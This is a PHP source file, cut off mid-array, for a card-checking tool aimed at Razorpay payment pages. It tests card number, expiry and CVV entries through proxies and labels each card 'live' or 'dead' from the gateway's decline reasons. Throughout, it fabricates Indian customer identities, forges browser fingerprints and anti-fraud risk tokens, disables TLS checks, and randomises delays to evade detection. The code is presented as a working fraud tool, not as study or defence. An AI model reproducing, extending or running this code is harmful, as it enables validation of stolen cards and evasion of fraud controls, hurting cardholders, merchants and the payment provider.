<?php

class RazorpayChecker {
    private const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36 Edg/148.0.0.0";
    private const SEC_CH_UA = '"Chromium";v="148", "Microsoft Edge";v="148", "Not/A)Brand";v="99"';
    private const SEC_CH_UA_PLATFORM = '"Windows"';
    private const SEC_CH_UA_MOBILE = '?0';
    private const ACCEPT_HTML = "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8";
    private const ACCEPT_JSON = "application/json";
    private const ACCEPT_ALL = "*/*";
    private const ACCEPT_LANG = "en-US,en;q=0.9,en-IN;q=0.8";
    private const ACCEPT_ENCODING = "gzip, deflate, br, zstd";
    private const TIMEOUT = 60;
    private const CONNECT_TIMEOUT = 30;

    private const DEAD_CODES = [
        "card_not_enrolled", "payment_risk_check_failed", "card_declined", "declined",
        "invalid_card_number", "card_expired", "expired_card", "authentication_failed",
        "payment_cancelled", "payment_failed", "card_disabled", "lost_card", "stolen_card",
        "prepaid_card_blocked", "prepaid_not_supported"
    ];

    private const FIRST_NAMES = ["Aarav", "Vivaan", "Aditya", "Vihaan", "Arjun", "Sai", "Arnav", "Ayaan", "Krishna", "Ishaan", "Shaurya", "Atharv", "Darsh", "Aarush", "Kabir", "Raj", "Rohan", "Karan", "Vikram", "Rahul", "Priya", "Ananya", "Diya", "Neha", "Sneha", "Pooja", "Riya", "Kavya", "Isha", "Sanya", "Meera", "Tanya", "Nisha", "Aisha", "Fatima", "Zara"];
    private const LAST_NAMES = ["Sharma", "Kumar", "Singh", "Patel", "Gupta", "Reddy", "Nair", "Menon", "Iyer", "Rao", "Joshi", "Mehta", "Shah", "Desai", "Pandey", "Mishra", "Agarwal", "Banerjee", "Chatterjee", "Das", "Ghosh", "Malhotra", "Verma", "Yadav", "Thakur", "Chauhan", "Rajput", "Jain", "Bhat", "Kulkarni"];
    private const STREETS = ["Gandhi Road", "Nehru Street", "Tagore Lane", "Shivaji Marg", "Ambedkar Nagar", "Lajpat Nagar", "Rajendra Place", "Karol Bagh", "Connaught Place", "Bandra West", "Andheri East", "Koramangala", "Indiranagar", "Hitech City", "Salt Lake", "Park Street", "MG Road", "Brigade Road", "Anna Salai", "T Nagar"];
    private const CITIES = ["New Delhi", "Mumbai", "Bangalore", "Hyderabad", "Chennai", "Kolkata", "Pune", "Ahmedabad", "Jaipur", "Lucknow", "Kanpur", "Nagpur", "Indore", "Thane", "Bhopal", "Visakhapatnam", "Patna", "Vadodara", "Ghaziabad", "Ludhiana"];
    private const STATES = ["DL", "MH", "KA", "TS", "TN", "WB", "RJ", "UP", "MP", "GJ"];

    private $cookieJar = [];
    private $rzp_checkout_anon_id = "";
    private $rzp_tid = "";
    private $parsedUrl = [];
    private $urlType = "";

    private function fakeName(): string {
        return self::FIRST_NAMES[array_rand(self::FIRST_NAMES)] . " " . self::LAST_NAMES[array_rand(self::LAST_NAMES)];
    }

    private function fakeEmail(): string {
        $fn = strtolower(self::FIRST_NAMES[array_rand(self::FIRST_NAMES)]);
        $ln = strtolower(self::LAST_NAMES[array_rand(self::LAST_NAMES)]);
        return $fn . "." . $ln . rand(10, 9999) . "@gmail.com";
    }

    private function fakeIndianPhone(): string {
        $prefixes = ["6", "7", "8", "9"];
        $prefix = $prefixes[array_rand($prefixes)];
        return "+91" . $prefix . rand(0, 9) . rand(0, 9) . rand(0, 9) . rand(0, 9) . rand(0, 9) . rand(0, 9) . rand(0, 9) . rand(0, 9) . rand(0, 9);
    }

    private function fakeAddr(): array {
        return [
            rand(1, 999) . "/" . rand(1, 99) . ", " . self::STREETS[array_rand(self::STREETS)],
            self::CITIES[array_rand(self::CITIES)],
            self::STATES[array_rand(self::STATES)],
            str_pad((string)rand(110001, 999999), 6, "0", STR_PAD_LEFT)
        ];
    }

    private function qp(array $d): array {
        return array_filter($d, function($v) {
            return $v !== null && $v !== "";
        });
    }

    private function parseProxy(string $raw): ?array {
        $raw = trim($raw ?? "");
        if (!$raw) return null;
        $lower = strtolower($raw);
        if (in_array($lower, ["none", "null", "false", "0", "no", "off", "-"])) return null;

        $proxy = ["url" => "", "user" => "", "pass" => "", "type" => CURLPROXY_HTTP];

        if (strpos($raw, "http://") === 0 || strpos($raw, "https://") === 0) {
            $parsed = parse_url($raw);
            if ($parsed) {
                $proxy["url"] = $parsed["host"] . ":" . ($parsed["port"] ?? 80);
                if (!empty($parsed["user"])) $proxy["user"] = urldecode($parsed["user"]);
                if (!empty($parsed["pass"])) $proxy["pass"] = urldecode($parsed["pass"]);
                return $proxy;
            }
        }
        if (strpos($raw, "socks4://") === 0) {
            $parsed = parse_url($raw);
            $proxy["type"] = CURLPROXY_SOCKS4;
            if ($parsed) {
                $proxy["url"] = $parsed["host"] . ":" . ($parsed["port"] ?? 1080);
                if (!empty($parsed["user"])) $proxy["user"] = urldecode($parsed["user"]);
                if (!empty($parsed["pass"])) $proxy["pass"] = urldecode($parsed["pass"]);
                return $proxy;
            }
        }
        if (strpos($raw, "socks5://") === 0) {
            $parsed = parse_url($raw);
            $proxy["type"] = CURLPROXY_SOCKS5;
            if ($parsed) {
                $proxy["url"] = $parsed["host"] . ":" . ($parsed["port"] ?? 1080);
                if (!empty($parsed["user"])) $proxy["user"] = urldecode($parsed["user"]);
                if (!empty($parsed["pass"])) $proxy["pass"] = urldecode($parsed["pass"]);
                return $proxy;
            }
        }

        $parts = explode(":", $raw);
        if (count($parts) === 4) {
            list($h, $p, $u, $pw) = $parts;
            $proxy["url"] = "{$h}:{$p}";
            $proxy["user"] = $u;
            $proxy["pass"] = $pw;
            return $proxy;
        }

        if (count($parts) === 2) {
            $proxy["url"] = "{$parts[0]}:{$parts[1]}";
            return $proxy;
        }

        $proxy["url"] = $raw;
        return $proxy;
    }

    private function cleanDesc(string $desc): string {
        return str_replace(
            " Try another payment method or contact your bank for details.",
            "",
            trim($desc ?? "")
        );
    }

    private function isDeadCode(?string $reason): bool {
        return in_array(strtolower(trim($reason ?? "")), self::DEAD_CODES);
    }

    private function classify(string $desc, ?string $reason): array {
        $desc = $this->cleanDesc($desc) ?: "Payment failed";
        $code = trim($reason ?? "unknown");

        if (stripos($desc, "prepaid") !== false || stripos($desc, "not supported") !== false) {
            return ["status" => "dead", "approved" => false, "message" => $desc, "code" => $code];
        }

        if ($this->isDeadCode($reason)) {
            return ["status" => "dead", "approved" => false, "message" => $desc, "code" => $code];
        }
        $lower = strtolower($desc);
        if (strpos($lower, "insufficient") !== false || strpos($lower, "maximum transaction limit") !== false) {
            return ["status" => "live", "approved" => true, "message" => $desc, "code" => $code];
        }
        if (strpos($lower, "cvv") !== false || strpos($lower, "incorrect_cvv") !== false) {
            return ["status" => "live", "approved" => true, "message" => $desc, "code" => $code];
        }
        if (in_array(strtolower(trim($reason ?? "")), ["bank_technical_error", "issuer_bank_unavailable", "gateway_error", "payment_processing_failed"])) {
            return ["status" => "live", "approved" => true, "message" => $desc, "code" => $code];
        }
        if (strpos($lower, "temporary issue") !== false || strpos($lower, "refunded in 4-5 business days") !== false) {
            return ["status" => "live", "approved" => true, "message" => $desc, "code" => $code];
        }
        return ["status" => "dead", "approved" => false, "message" => $desc, "code" => $code];
    }

    private function extractCookies(string $headerStr): void {
        preg_match_all('/Set-Cookie:\s*([^=]+)=([^;]+)/i', $headerStr, $matches, PREG_SET_ORDER);
        foreach ($matches as $match) {
            $name = trim($match[1]);
            $value = trim($match[2]);
            $this->cookieJar[$name] = $value;
            if ($name === "rzp_checkout_anon_id") {
                $this->rzp_checkout_anon_id = $value;
            }
            if ($name === "rzp_tid") {
                $this->rzp_tid = $value;
            }
        }
    }

    private function buildCookieString(): string {
        $parts = [];
        foreach ($this->cookieJar as $name => $value) {
            $parts[] = "{$name}={$value}";
        }
        return implode("; ", $parts);
    }

    private function randomDelay(int $minMs = 200, int $maxMs = 800): void {
        usleep(rand($minMs * 1000, $maxMs * 1000));
    }

    private function httpRequest(string $url, string $method = "GET", array $headers = [], $data = null, array $options = []): array {
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_TIMEOUT, self::TIMEOUT);
        curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, self::CONNECT_TIMEOUT);
        curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
        curl_setopt($ch, CURLOPT_HEADER, true);
        curl_setopt($ch, CURLOPT_TCP_NODELAY, true);
        curl_setopt($ch, CURLOPT_ENCODING, "");

        if (!empty($options["cookie_file"]) && file_exists($options["cookie_file"])) {
            curl_setopt($ch, CURLOPT_COOKIEJAR, $options["cookie_file"]);
            curl_setopt($ch, CURLOPT_COOKIEFILE, $options["cookie_file"]);
        }

        if (!empty($this->cookieJar)) {
            curl_setopt($ch, CURLOPT_COOKIE, $this->buildCookieString());
        }

        if ($method === "POST") {
            curl_setopt($ch, CURLOPT_POST, true);
            if ($data !== null) {
                if (is_array($data) && isset($headers["Content-Type"]) && $headers["Content-Type"] === "application/json") {
                    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
                } elseif (is_array($data)) {
                    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
                } else {
                    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
                }
            }
        }

        $defaultHeaders = [
            "Accept-Encoding" => self::ACCEPT_ENCODING,
            "Accept-Language" => self::ACCEPT_LANG,
            "Cache-Control" => "no-cache",
            "Connection" => "keep-alive",
            "DNT" => "1",
            "Pragma" => "no-cache",
            "sec-ch-ua" => self::SEC_CH_UA,
            "sec-ch-ua-mobile" => self::SEC_CH_UA_MOBILE,
            "sec-ch-ua-platform" => self::SEC_CH_UA_PLATFORM,
            "Upgrade-Insecure-Requests" => "1",
            "User-Agent" => self::UA
        ];

        $mergedHeaders = array_merge($defaultHeaders, $headers);
        $headerArray = [];
        foreach ($mergedHeaders as $key => $value) {
            $headerArray[] = "$key: $value";
        }
        curl_setopt($ch, CURLOPT_HTTPHEADER, $headerArray);

        if (!empty($options["proxy"]) && is_array($options["proxy"])) {
            $proxy = $options["proxy"];
            curl_setopt($ch, CURLOPT_PROXY, $proxy["url"]);
            curl_setopt($ch, CURLOPT_PROXYTYPE, $proxy["type"]);

            if (!empty($proxy["user"])) {
                curl_setopt($ch, CURLOPT_PROXYUSERPWD, $proxy["user"] . ":" . $proxy["pass"]);
            }

            if (strpos($url, "https://") === 0 && $proxy["type"] === CURLPROXY_HTTP) {
                curl_setopt($ch, CURLOPT_HTTPPROXYTUNNEL, true);
            }
        }

        if (!empty($options["cookies"])) {
            $cookieStr = "";
            foreach ($options["cookies"] as $key => $value) {
                $cookieStr .= "$key=$value; ";
            }
            if (!empty($this->cookieJar)) {
                $cookieStr .= $this->buildCookieString();
            }
            curl_setopt($ch, CURLOPT_COOKIE, $cookieStr);
        }

        $response = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        $headerSize = curl_getinfo($ch, CURLINFO_HEADER_SIZE);
        $curlErr = curl_error($ch);
        $curlErrNo = curl_errno($ch);
        curl_close($ch);

        $respHeaders = substr($response, 0, $headerSize);
        $body = substr($response, $headerSize);

        $this->extractCookies($respHeaders);

        if ($curlErr) {
            $errMsg = $curlErr;
            if ($curlErrNo === 7) {
                $errMsg = "Proxy connection failed (host unreachable): " . $curlErr;
            } elseif ($curlErrNo === 28) {
                $errMsg = "Proxy/Connection timeout: " . $curlErr;
            } elseif ($curlErrNo === 56) {
                $errMsg = "Proxy recv failure: " . $curlErr;
            } elseif ($curlErrNo === 5) {
                $errMsg = "Proxy resolve failed: " . $curlErr;
            }
            return ["error" => $errMsg, "status" => 0, "body" => ""];
        }

        return ["status" => $httpCode, "body" => $body, "headers" => $respHeaders];
    }

    private function fetchBuilds(array $proxyKw = []): array {
        $response = $this->httpRequest("https://checkout.razorpay.com/v1/checkout.js", "GET", [], null, $proxyKw);
        if ($response["status"] !== 200) {
            if ($response["status"] === 0) {
                throw new Exception("Proxy error: " . ($response["error"] ?? "unknown"));
            }
            throw new Exception("failed to fetch checkout.js (HTTP " . $response["status"] . ")");
        }
        $js = $response["body"];

        preg_match_all("/[a-f0-9]{40}/", $js, $matches);
        $shas = array_unique($matches[0]);
        if (empty($shas)) {
            throw new Exception("failed to read build ids from checkout.js");
        }

        $build = $shas[0];
        $build_v1 = $shas[1] ?? $shas[0];
        $numeric = "26589118452";

        foreach (["v2-entry.modern.js", "v2-entry.js"] as $path) {
            $url = "https://checkout-static-next.razorpay.com/build/{$build}/{$path}";
            $response = $this->httpRequest($url, "GET", [], null, $proxyKw);
            if ($response["status"] === 200) {
                $entry = $response["body"];
                if (preg_match("/const o=(\d{10,12})/", $entry, $m) || preg_match("/=(\d{10,12}),s=!1/", $entry, $m)) {
                    $numeric = $m[1];
                    break;
                }
            }
        }

        return [$build, $build_v1, $numeric];
    }

    private function jsonResponse(array $response, string $step, bool $allowError = false): array {
        if (!$allowError && $response["status"] !== 200) {
            throw new Exception("[{$step}] HTTP {$response["status"]}: " . substr($response["body"], 0, 500));
        }
        $data = json_decode($response["body"], true);
        if ($data === null) {
            throw new Exception("[{$step}] Invalid JSON: " . substr($response["body"], 0, 500));
        }
        return $data;
    }

    private function extractErrorDesc(array $body): string {
        $err = $body["error"] ?? [];
        $desc = $this->cleanDesc($err["description"] ?? "");
        return $desc ?: "Payment failed";
    }

    private function tryParseError(array $response, string $step): ?array {
        if ($response["status"] >= 400 && $response["status"] < 500) {
            $data = json_decode($response["body"], true);
            if ($data !== null && isset($data["error"])) {
                $desc = $this->extractErrorDesc($data);
                $reason = $data["error"]["reason"] ?? $data["error"]["code"] ?? null;
                return $this->classify($desc, $reason);
            }
        }
        return null;
    }

    private function generateShieldContext(string $checkout_id, string $device_id, string $h): string {
        $shieldData = [
            "device_id" => $device_id,
            "checkout_id" => $checkout_id,
            "fhash" => $h,
            "tz" => "330",
            "platform" => "browser",
            "os" => "windows",
            "browser" => "edge",
            "browser_version" => "148",
            "screen_width" => "1920",
            "screen_height" => "1080",
            "color_depth" => "24",
            "pixel_ratio" => "1",
            "language" => "en-US",
            "timezone" => "Asia/Kolkata",
            "touch" => false,
            "webgl" => true,
            "canvas" => true,
            "fonts" => ["Arial", "Times New Roman", "Courier New", "Georgia", "Verdana"],
            "plugins" => ["Chrome PDF Plugin", "Native Client", "Widevine Content Decryption Module"],
            "webdriver" => false,
            "webrtc" => true
        ];
        return base64_encode(json_encode($shieldData));
    }

    private function generateSardineToken(string $checkout_id, string $device_id): string {
        $sardineData = [
            [
                "name" => "sardine",
                "metadata" => [
                    "session_id" => $checkout_id,
                    "device_id" => $device_id,
                    "client_token" => hash("sha256", $checkout_id . "sardine_salt_" . time()),
                    "timestamp" => time() * 1000,
                    "version" => "2.1.0"
                ]
            ]
        ];
        return base64_encode(json_encode($sardineData));
    }

    // AUTO-DETECT: Parse payment page data for any URL type
    private function parsePaymentPage(string $html, string $url): array {
        $result = [
            "key_id" => "",
            "keyless_header" => "",
            "plink" => "",
            "ppid" => "",
            "amount" => "",
            "currency" => "INR",
            "customer_email" => "",
            "customer_contact" => "",
            "page_type" => "unknown"
        ];

        // Pattern 1: Standard pages.razorpay.com/shortname
        if (preg_match('/var data = ({.*?});/s', $html, $m)) {
            $d = json_decode($m[1], true);
            if ($d) {
                $result["key_id"] = $d["key_id"] ?? "";
                $result["keyless_header"] = $d["keyless_header"] ?? "";
                $result["plink"] = $d["payment_link"]["id"] ?? "";
                $result["ppid"] = $d["payment_link"]["payment_page_items"][0]["id"] ?? "";
                $result["amount"] = $d["payment_link"]["amount"] ?? ($d["amount"] ?? "");
                $result["currency"] = $d["payment_link"]["currency"] ?? ($d["currency"] ?? "INR");
                $result["customer_email"] = $d["customer"]["email"] ?? "";
                $result["customer_contact"] = $d["customer"]["contact"] ?? "";
                $result["page_type"] = "var_data";
            }
        }

        // Pattern 2: pages.razorpay.com/pl_xxx/view - inline JSON in script tags
        if (empty($result["plink"]) && preg_match('/"payment_link"\s*:\s*({[^}]+})/s', $html, $m)) {
            $plinkData = json_decode($m[1] . "}", true);
            if ($plinkData && isset($plinkData["id"])) {
                $result["plink"] = $plinkData["id"];
                $result["ppid"] = $plinkData["payment_page_items"][0]["id"] ?? "";
                $result["amount"] = $plinkData["amount"] ?? "";
                $result["currency"] = $plinkData["currency"] ?? "INR";
                $result["page_type"] = "inline_json";
            }
        }

        // Pattern 3: Extract from __DATA__ or window.__INITIAL_STATE__
        if (empty($result["plink"])) {
            foreach (["window.__DATA__", "window.__INITIAL_STATE__", "var __DATA__"] as $pattern) {
                if (preg_match('/' . preg_quote($pattern, '/') . '\s*=\s*({.*?});/s', $html, $m)) {
                    $d = json_decode($m[1], true);
                    if ($d) {
                        $result["key_id"] = $d["key_id"] ?? ($d["merchant"]["key_id"] ?? "");
                        $result["keyless_header"] = $d["keyless_header"] ?? ($d["merchant"]["keyless_header"] ?? "");
                        $result["plink"] = $d["payment_link"]["id"] ?? ($d["plink"] ?? ($d["id"] ?? ""));
                        if (isset($d["payment_link"]["payment_page_items"][0]["id"])) {
                            $result["ppid"] = $d["payment_link"]["payment_page_items"][0]["id"];
                        } elseif (isset($d["payment_page_items"][0]["id"])) {
                            $result["ppid"] = $d["payment_page_items"][0]["id"];
                        }
                        $result["amount"] = $d["payment_link"]["amount"] ?? ($d["amount"] ?? "");
                        $result["currency"] = $d["payment_link"]["currency"] ?? ($d["currency"] ?? "INR");
                        $result["page_type"] = "window_data";
                        break;
                    }
                }
            }
        }

        // Pattern 4: Direct pl_ ID extraction from URL or page
        if (empty($result["plink"])) {
            if (preg_match('/(pl_[A-Za-z0-9]+)/', $url, $m) || preg_match('/(pl_[A-Za-z0-9]+)/', $html, $m)) {
                $result["plink"] = $m[1];
                $result["page_type"] = "url_extract";
            }
        }

        // Pattern 5: Extract key_id from various patterns
        if (empty($result["key_id"]) && empty($result["keyless_header"])) {
            if (preg_match('/rzp_(live|test)_[A-Za-z0-9]+/', $html, $m)) {
                $result["key_id"] = $m[0];
            }
        }

        // Pattern 6: Extract from meta tags or data attributes
        if (empty($result["plink"])) {
            if (preg_match('/data-payment-link-id="(pl_[^"]+)"/', $html, $m)) {
                $result["plink"] = $m[1];
            }
            if (preg_match('/data-payment-page-item-id="(ppi_[^"]+)"/', $html, $m)) {
                $result["ppid"] = $m[1];
            }
        }

        return $result;
    }

    // AUTO-DETECT: Build order data based on URL type
    private function buildOrderData(array $pageData, int $amount): array {
        $orderData = [
            "notes" => ["comment" => "", "name" => $this->fakeName()],
            "line_items" => []
        ];

        if (!empty($pageData["ppid"])) {
            $orderData["line_items"][] = [
                "payment_page_item_id" => $pageData["ppid"],
                "amount" => $amount
            ];
        }

        // Some URLs require additional fields
        if (!empty($pageData["customer_email"])) {
            $orderData["customer"] = [
                "email" => $pageData["customer_email"],
                "contact" => $pageData["customer_contact"] ?: $this->fakeIndianPhone()
            ];
        }

        return $orderData;
    }

    public function checkCard(string $targetUrl, string $cardEntry, string $proxyUrl = "", int $amount = 100, bool $debug = false): array {
        $parts = explode("|", $cardEntry);
        if (count($parts) < 4) {
            return ["Card" => $cardEntry, "Status" => "Error", "Response" => "bad format - use cc|mm|yy|cvv", "Time" => "0s"];
        }

        $cc = $parts[0];
        $mm = str_pad($parts[1], 2, "0", STR_PAD_LEFT);
        $yy = substr($parts[2], -2);
        $cvv = $parts[3];

        $px = $this->parseProxy($proxyUrl);
        $proxyKw = $px ? ["proxy" => $px] : [];

        $cookieFile = tempnam(sys_get_temp_dir(), "rzp_");
        $proxyKw["cookie_file"] = $cookieFile;

        $t0 = microtime(true);
        list($line1, $city, $state, $zipcode) = $this->fakeAddr();
        $debugData = [];

        try {
            list($build, $build_v1, $numeric) = $this->fetchBuilds($proxyKw);

            $h = sha1(random_bytes(16));
            $ts = (string)(intval(microtime(true) * 1000));
            $rnd = str_pad((string)rand(0, 99999999), 8, "0", STR_PAD_LEFT);
            $rzp_device_id = "1.{$h}.{$ts}.{$rnd}";
            $unified_session_id = bin2hex(random_bytes(7));
            $checkout_id = bin2hex(random_bytes(7));

            $fp_seed = $rzp_device_id . "razorpay_fp_v2_salt";
            $fp = hash("sha256", $fp_seed);

            $shield_ctx = $this->generateShieldContext($checkout_id, $rzp_device_id, $h);
            $sardine = $this->generateSardineToken($checkout_id, $rzp_device_id);

            $parsedTarget = parse_url($targetUrl);
            $referrerDomain = $parsedTarget["host"] ?? "razorpay.me";
            $this->parsedUrl = $parsedTarget;

            $pageHeaders = [
                "Accept" => self::ACCEPT_HTML,
                "Accept-Language" => self::ACCEPT_LANG,
                "sec-ch-ua" => self::SEC_CH_UA,
                "sec-ch-ua-mobile" => self::SEC_CH_UA_MOBILE,
                "sec-ch-ua-platform" => self::SEC_CH_UA_PLATFORM,
                "Upgrade-Insecure-Requests" => "1",
                "Sec-Fetch-Dest" => "document",
                "Sec-Fetch-Mode" => "navigate",
                "Sec-Fetch-Site" => "none",
                "Sec-Fetch-User" => "?1"
            ];

            $this->randomDelay(300, 700);
            $response = $this->httpRequest($targetUrl, "GET", $pageHeaders, null, $proxyKw);
            if ($response["status"] !== 200) {
                return ["Card" => $cc, "Status" => "Error", "Response" => "failed to load payment page (HTTP " . $response["status"] . ")", "Time" => round(microtime(true) - $t0, 2) . "s"];
            }

            $text = $response["body"];

            // AUTO-DETECT: Parse page data
            $pageData = $this->parsePaymentPage($text, $targetUrl);

            if ($debug) {
                $debugData["page_type"] = $pageData["page_type"];
                $debugData["extracted"] = $pageData;
                $debugData["cookies"] = $this->cookieJar;
            }

            $kyid = $pageData["key_id"];
            $kh = $pageData["keyless_header"];
            $plink = $pageData["plink"];
            $ppid = $pageData["ppid"];

            if ((!$kyid && !$kh) || !$plink) {
                // Try fallback: some pages use API key in different format
                if (preg_match('/"key_id"\s*:\s*"(rzp_[^"]+)"/', $text, $m)) {
                    $kyid = $m[1];
                }
                if (preg_match('/"keyless_header"\s*:\s*"([^"]+)"/', $text, $m)) {
                    $kh = $m[1];
                }
                if (preg_match('/"id"\s*:\s*"(pl_[^"]+)"/', $text, $m)) {
                    $plink = $m[1];
                }
                if (preg_match('/"payment_page_items".*?"id"\s*:\s*"(ppi_[^"]+)"/', $text, $m)) {
                    $ppid = $m[1];
                }
            }

            if ((!$kyid && !$kh) || !$plink) {
                throw new Exception("Failed to extract required fields from payment page. Type: " . $pageData["page_type"]);
            }

            $sessParams = [
                "traffic_env" => "production",
                "build" => $build,
                "build_v1" => $build_v1,
                "checkout_v2" => "1",
                "new_session" => "1",
                "rzp_device_id" => $rzp_device_id,
                "unified_session_id" => $unified_session_id
            ];
            if ($kh) {
                $sessParams["keyless_header"] = $kh;
            }

            $pubHeaders = array_merge($pageHeaders, [
                "Accept" => self::ACCEPT_ALL,
                "Referer" => $targetUrl,
                "Sec-Fetch-Dest" => "iframe",
                "Sec-Fetch-Mode" => "navigate",
                "Sec-Fetch-Site" => "cross-site",
                "Sec-Fetch-Storage-Access" => "active"
            ]);

            $this->randomDelay(200, 500);
            $response = $this->httpRequest("https://api.razorpay.com/v1/checkout/public?" . http_build_query($sessParams), "GET", $pubHeaders, null, $proxyKw);
            if ($response["status"] !== 200) {
                return ["Card" => $cc, "Status" => "Error", "Response" => "session token fetch failed (HTTP " . $response["status"] . ")", "Time" => round(microtime(true) - $t0, 2) . "s"];
            }

            $pub = $response["body"];
            if (!preg_match('/window\.session_token\s*=\s*"([^"]+)"/', $pub, $mx)) {
                return ["Card" => $cc, "Status" => "Error", "Response" => "session token not found", "Time" => round(microtime(true) - $t0, 2) . "s"];
            }
            $sessid = $mx[1];

            // AUTO-DETECT: Build order data dynamically
            $orderData = $this->buildOrderData($pageData, $amount);

            $orderHeaders = [
                "Accept" => self::ACCEPT_JSON,
                "Content-Type" => "application/json",
                "Origin" => "https://" . $referrerDomain,
                "Referer" => "https://" . $referrerDomain . "/",
                "sec-ch-ua" => self::SEC_CH_UA,
                "sec-ch-ua-mobile" => self::SEC_CH_UA_MOBILE,
                "sec-ch-ua-platform" => self::SEC_CH_UA_PLATFORM,
                "Sec-Fetch-Dest" => "empty",
                "Sec-Fetch-Mode" => "cors",
                "Sec-Fetch-Site" => "same-site"
            ];

            $this->randomDelay(200, 600);
            $response = $this->httpRequest("https://api.razorpay.com/v1/payment_pages/{$plink}/order", "POST", $orderHeaders, $orderData, $proxyKw);
            $od = $this->jsonResponse($response, "order");
            $order_id = $od["order"]["id"] ?? ($od["id"] ?? "");

            if (!$order_id) {
                throw new Exception("Failed to get order_id from response");
            }

            $refUrl = "https://api.razorpay.com/v1/checkout/public?traffic_env=production" .
                      "&build={$build}&build_v1={$build_v1}&checkout_v2=1&new_session=1" .
                      "&rzp_device_id={$rzp_device_id}&unified_session_id={$unified_session_id}" .
                      "&session_token={$sessid}";

            $apiHeaders = [
                "Accept" => self::ACCEPT_ALL,
                "Accept-Language" => self::ACCEPT_LANG,
                "Content-Type" => "application/json",
                "Origin" => "https://checkout.razorpay.com",
                "Referer" => $refUrl,
                "sec-ch-ua" => self::SEC_CH_UA,
                "sec-ch-ua-mobile" => self::SEC_CH_UA_MOBILE,
                "sec-ch-ua-platform" => self::SEC_CH_UA_PLATFORM,
                "Sec-Fetch-Dest" => "empty",
                "Sec-Fetch-Mode" => "cors",
                "Sec-Fetch-Site" => "same-site",
                "Sec-Fetch-Storage-Access" => "active",
                "x-session-token" => $sessid
            ];

            if ($kyid) {
                $apiHeaders["Authorization"] = "Basic " . base64_encode($kyid . ":");
            } elseif ($kh) {
                $apiHeaders["Authorization"] = "Basic " . base64_encode($kh);
            }

            $ajaxHeaders = array_merge($apiHeaders, [
                "Content-Type" => "application/x-www-form-urlencoded",
                "Cache-Control" => "no-cache",
                "Pragma" => "no-cache"
            ]);

            $prefsBody = [
                "query" => [
                    ["resource" => "order"],
                    ["resource" => "methods"],
                    ["resource" => "checkout_config"]
                ],
                "query_params" => [
                    "device_id" => $rzp_device_id,
                    "rtb_device_id" => $h,
                    "amount" => (string)$amount,
                    "currency" => $pageData["currency"] ?: "INR",
                    "checkout_id" => $checkout_id,
                    "order_id" => $order_id,
                    "payment_link_id" => $plink,
                    "platform" => "browser",
                    "referrer_domain" => $referrerDomain,
                    "device_type" => "desktop"
                ],
                "action" => "get"
            ];

            $prefsParams = $this->qp([
                "x_entity_id" => $order_id,
                "session_token" => $sessid,
                "keyless_header" => $kh
            ]);

            $this->randomDelay(300, 700);
            $response = $this->httpRequest("https://api.razorpay.com/v2/standard_checkout/preferences?" . http_build_query($prefsParams), "POST", $apiHeaders, $prefsBody, $proxyKw);
            $prefs = $this->jsonResponse($response, "preferences");

            $serverShield = $prefs["shield_data"]["shield_context"] ?? "";
            if (!empty($serverShield)) {
                $shield_ctx = $serverShield;
            }

            $cookies = [
                "testcookie" => "1",
                "user_fingerprint_v2" => $fp
            ];
            if (!empty($this->rzp_checkout_anon_id)) {
                $cookies["rzp_checkout_anon_id"] = $this->rzp_checkout_anon_id;
            }
            if (!empty($this->rzp_tid)) {
                $cookies["rzp_tid"] = $this->rzp_tid;
            }

            $iinParams = $this->qp([
                "key_id" => $kyid,
                "session_token" => $sessid,
                "keyless_header" => $kh,
                "iin" => substr($cc, 0, 6)
            ]);

            $this->randomDelay(200, 500);
            $response = $this->httpRequest("https://api.razorpay.com/v1/standard_checkout/payment/iin?" . http_build_query($iinParams), "GET", $apiHeaders, null, array_merge($proxyKw, ["cookies" => $cookies]));

            $iinErr = $this->tryParseError($response, "iin");
            if ($iinErr !== null) {
                $elapsed = round(microtime(true) - $t0, 2);
                $res = $this->formatResponse($cc, $iinErr, $elapsed);
                if ($debug) $res["debug"] = $debugData;
                return $res;
            }

            $iin = $this->jsonResponse($response, "iin");

            $cbParams = $this->qp([
                "x_entity_id" => $order_id,
                "keyless_header" => $kh
            ]);

            $cbData = [
                "identifiers" => [
                    "merchant" => ["country" => "IN"],
                    "card" => [
                        "country" => $iin["country"] ?? "",
                        "dcc_blacklisted" => $iin["dcc_blacklisted"] ?? false,
                        "network" => $iin["network"] ?? "",
                        "currency" => $iin["bin_currency"] ?? ""
                    ],
                    "method" => "card",
                    "payment_currency" => $pageData["currency"] ?: "INR"
                ],
                "forex_charges" => [
                    "amount" => $amount,
                    "currency" => $pageData["currency"] ?: "INR",
                    "filters" => ["method" => "card"]
                ]
            ];

            $this->randomDelay(200, 500);
            $response = $this->httpRequest("https://api.razorpay.com/payments_cross_border_live/v1/checkout/cb_flows?" . http_build_query($cbParams), "POST", $apiHeaders, $cbData, array_merge($proxyKw, ["cookies" => $cookies]));
            $cb = $this->jsonResponse($response, "cb_flows");

            $contact = $pageData["customer_contact"] ?: $this->fakeIndianPhone();
            $fakeName = $this->fakeName();
            $fakeEmail = $pageData["customer_email"] ?: $this->fakeEmail();

            $ajaxData = [
                "notes[comment]" => "",
                "payment_link_id" => $plink,
                "contact" => $contact,
                "email" => $fakeEmail,
                "currency" => $pageData["currency"] ?: "INR",
                "_[checkout_id]" => $checkout_id,
                "_[device.id]" => $rzp_device_id,
                "_[library]" => "checkoutjs",
                "_[platform]" => "browser",
                "_[os]" => "windows",
                "_[referer]" => $targetUrl,
                "_[shield][fhash]" => $h,
                "_[shield][tz]" => "330",
                "_[device_id]" => $rzp_device_id,
                "_[build]" => $numeric,
                "_[request_index]" => "1",
                "amount" => (string)$amount,
                "order_id" => $order_id,
                "user_risk_providers_token" => $sardine,
                "method" => "card",
                "card[number]" => $cc,
